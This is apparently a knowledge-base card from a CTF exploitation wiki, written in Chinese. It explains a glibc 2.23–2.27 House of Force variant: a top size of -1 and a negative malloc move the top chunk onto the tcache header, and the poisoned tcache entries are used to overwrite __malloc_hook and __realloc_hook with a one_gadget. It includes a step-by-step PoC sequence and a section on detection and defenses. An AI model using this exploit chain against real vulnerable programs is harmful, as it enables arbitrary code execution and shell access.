---
id: binary-pwn-heap-house-of-force-negative-alloc-tcache-header-poison-malloc-hook
title: House of Force 进阶：无堆泄露时改 top size 为 -1，负向申请把堆控回 tcache 头，毒化 fd/entries 打 __malloc_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-force-negative-alloc-tcache-header-poison
tags:
- pwn
- heap
- glibc
- tcache
- house-of-force
- top-chunk
- malloc-hook
- onegadget
- ctf
cve: []
severity: high
confidence: medium
affected_versions: glibc 2.23–2.27（原文标记）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1162
  verified_at: '2026-12-13T14:20:58+08:00'
  notes: 已对照原文全文与15张图核对：add malloc((int)size) 可负、free 实为加密、edit 无长度校验、top size 改 -1、add(-0x22010) 后 add(0x100) 取 tcache 头、0x07*0x30+p64(__malloc_hook-8)*0x10 污染、__realloc_hook=one_gadget(0x4f2c5)/__malloc_hook=realloc+2、最终 whoami 均一致；已修正 realloc+2 栈方向表述为跳过 push 使 rsp 高 8 字节（原文 rsp 上调 0x8）；affected_versions glibc 2.23–2.27 按原文；未复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-force-negative-alloc-tcache-header-poison-malloc-hook/
draft: false
kb_aliases:
- House of Force 进阶
- tcache 头污染
- 负向申请
- top chunk size 改为 -1
- 无堆地址泄露
- tcache 毒化 malloc_hook
- realloc+2 调栈帧
- one_gadget 栈对齐
---

## 一句话结论

经典 House of Force 需要同时泄露 libc 与堆地址才能把 top 抬到 `__malloc_hook`；当只能泄露 libc、拿不到堆地址时，可以把 top chunk 的 `size` 改成 `-1`，再提交一个负的分配大小（转成巨大的 `size_t`）让 top **向低地址**移动固定距离、落到堆起始处的 tcache 头（`tcache_perthread_struct`），随后覆写 tcache 的 counts/entries 把下一次同尺寸申请的 fd 指向 `__malloc_hook` 附近，取得该地址的写权限后布置 `__malloc_hook`/`__realloc_hook`，最后用 `realloc+2` 调好栈帧触发 one_gadget。

## 原理

- **为什么无堆泄露也能打**：tcache 头位于堆起始处，与“当前 top”之间的距离只取决于程序固定的分配序列，不含 ASLR 随机量——本地调试量出这段相对距离（示例 `0x22010`）后，用一次负向申请即可把 top 挪到 tcache 头，不需要知道堆基址的绝对值。
- **为什么负向申请成立**：`malloc(size)` 的 `size` 是 `size_t`；传入负数（如 `-0x22010`）会被当作 `2^64 - 0x22010` 的超大请求。`_int_malloc` 的 top 分支在 glibc 2.23–2.27 只检查 `nb + MINSIZE <= top->size`；把 top 的 `size` 改成 `0xffffffffffffffff`（-1）后该检查恒成立，于是 `victim = top`、新 top = `victim + nb` 回绕到低地址，正好落在 tcache 头。
- **为什么先要泄露 libc**：本链仍需 `__malloc_hook`、`__realloc_hook`、one_gadget 的绝对地址，因此先用 house of orange 的早期思路制造 unsorted bin 并 `show` 泄露一个 libc 指针（示例偏移 `0x3ebca0`）。但全程不需要 heap 泄露。
- **tcache 头污染**：拿到 tcache 头所在的 chunk 后，edit 写入构造数据：一批 `counts`（示例 `0x07` 重复填充，使多个 size 类的 count 非零）+ 多条 `entries` 指向 `__malloc_hook - 8`。随后一次同尺寸申请会从对应 bin 取块，返回攻击者指定的地址，从而获得对 hook 区的写权限。
- **hook 布置与 realloc+2 调栈帧**：在 `__malloc_hook - 8` 处写入两个字：`__realloc_hook = one_gadget`、`__malloc_hook = realloc + 2`。`malloc` 入口先调 `__malloc_hook`，即 `realloc+2`；跳过 realloc 开头的 `push` 使执行到内部 `jmp rax` 时的 rsp 比正常进入 realloc 高 8 字节（示例中由 `rsp & 0xf == 8` 变为 `rsp & 0xf == 0`），既满足 one_gadget 的 `rsp & 0xf == 0` 对齐，又让 `__realloc_hook` 在 realloc 内部被调用时以该栈帧进入 one_gadget（同时满足 `rsp+0x50` 可写、`rcx == NULL` 等约束）。下一次 `malloc` 即触发 getshell。
- **与经典 House of Force 的差异**：经典打法把 top 抬到 `__malloc_hook` 直接写 hook，需要 heap 基址参与距离计算；本变体把 top 落到 tcache 头（相对距离固定），再用 tcache  poisoning 完成对任意 libc 地址的写，绕开了 heap 泄露。

## 触发条件

- glibc 2.23–2.27（有 `__malloc_hook`/`__realloc_hook`、tcache 已引入、top size 尚无 2.29 的合理性检查）。
- 程序无 free 或 free 不可用，但存在堆溢出/可控 edit（示例为“输入多少字节读多少字节”的 edit 溢出），且 `malloc` 大小由用户输入直接决定（可传负数）。
- 能泄露 libc（如把旧 top 推入 unsorted bin 后 show）。
- 能进行至少两次同尺寸申请以命中毒化后的 tcache 项，并有一次触发 malloc 的机会。
- 目标 libc 下有可用 one_gadget，且能通过 `realloc+2` 满足其栈约束。

## 利用步骤

1. 用 house of orange 前期思路泄露 libc：先溢出修改 top size 使旧 top 满足进入 unsorted bin 的条件（示例改 `0xd91`），申请大块 `0x1008` 让旧 top 进 unsorted bin，再申请 `0xd60` 并从其中 `show` 出 libc 指针，算出 libc 基址与 `__malloc_hook - 8`、`realloc + 2` 地址。
2. 覆盖 top chunk 的 size 为 `0xffffffffffffffff`：在示例中 edit 0x1008 块并在块尾溢出写入 `-1`，注意要改的是**当前** top（0x1008 块之后的 top），而不是屏幕上旧 top 的结构。
3. 负向申请把 top 移到 tcache 头：`add(-0x22010)`（数值按本地堆布局量出，令新 top 落在 tcache 头）。
4. 申请一个 0x100 块（此时返回 tcache 头区域），edit 写入 `counts` 与指向 `__malloc_hook - 8` 的 `entries`，污染 tcache。
5. 再申请同尺寸块，返回 `__malloc_hook - 8` 附近；edit 写入 `p64(one_gadget) + p64(realloc + 2)`，分别落到 `__realloc_hook` 与 `__malloc_hook`。
6. 再触发一次 `malloc`（任意申请），`__malloc_hook = realloc+2` → `__realloc_hook = one_gadget`，在调好的栈帧下执行 getshell。

## PoC

关键操作序列（伪代码，偏移按目标 libc 调整）：

```python
add(0x18)                                   # 0
edit(0, b'a'*0x18 + p64(0xd91))             # 改 top size，准备 house of orange 泄露
add(0x1008)                                 # 1: 旧 top 进 unsorted bin
add(0xd60)                                  # 2
show(2); libc.address = l64() - 0x3ebca0    # 泄露 libc

edit(1, b'\x00'*0x1008 + p64(0xffffffffffffffff))   # 关键：把当前 top 的 size 改为 -1
add(-0x22010)                               # 3: 负向申请，top 回退到 tcache 头
add(0x100)                                  # 4: 返回 tcache 头区域
edit(4, b'\x07'*0x30 + p64(libc.sym['__malloc_hook']-8)*0x10 + b'\n')  # 毒化 counts/entries
add(0x100)                                  # 5: 返回 __malloc_hook-8
edit(5, p64(ogg) + p64(libc.sym['realloc']+2))       # __realloc_hook=ogg, __malloc_hook=realloc+2
add(0x100)                                  # 触发 malloc hook -> one_gadget -> shell
```

说明：`ogg` 为 one_gadget 地址（示例在 libc 基址 + `0x4f2c5` 一类）；one_gadget 需满足 `rsp+0x50` 可写、`rsp & 0xf == 0`、`rcx == NULL`，`realloc+2` 的作用就是跳过函数开头的 push、把栈帧下移 8 字节使其成立。`-0x22010` 为示例程序分配序列下 top 到 tcache 头的相对距离，换程序需重新量取。

## 变体与关联

- **与经典 House of Force 的关系**：[[binary-pwn-heap-house-of-force-topchunk-to-malloc-hook]] 直接把 top 抬到 `__malloc_hook` 写 `system`，前提是 libc + heap 双泄露；本卡把 top 落到 tcache 头再毒化 entries，只需 libc 泄露，适用于“有溢出、无 free、无堆泄露”的题型。
- **tcache 毒化变体**：污染目标可换成 `__free_hook`、`.bss` 全局函数指针或 `_IO_list_all`；glibc 2.34+ 移除 hook 后需转向 FSOP（如 House of Apple2）。
- **one_gadget 适配**：若 `realloc+2` 仍不满足约束，可改用 `realloc+4`/其它入口或换 one_gadget；也可把 `__malloc_hook` 写成 `setcontext` 一类做栈迁移。
- 边界：top size 的 `-1` 与负向申请依赖 2.29 前的 top 检查缺失；glibc 2.29+ 会拒绝超大 top size / 异常申请，safetaking 也会影响 tcache 毒化；tcache 相对距离随程序分配序列变化，需本地校准。

## 检测与防御

- 升级 glibc 到 2.29+（top size 合理性检查）与 2.34+（移除 `__malloc_hook`/`__realloc_hook`），本链即断开。
- 代码侧：`malloc` 大小参数做有符号/上限校验，拒绝负数与超大值；读入长度与已分配大小严格一致，消除 edit 溢出；避免把未初始化/已释放内容 show 给用户。
- 检测：异常巨大的 `malloc` 请求（接近 `SIZE_MAX`）、top chunk 出现在堆起始 tcache 头附近、tcache counts/entries 被改成 libc 地址、`__malloc_hook`/`__realloc_hook` 被写入非 NULL 且指向 one_gadget 区域。
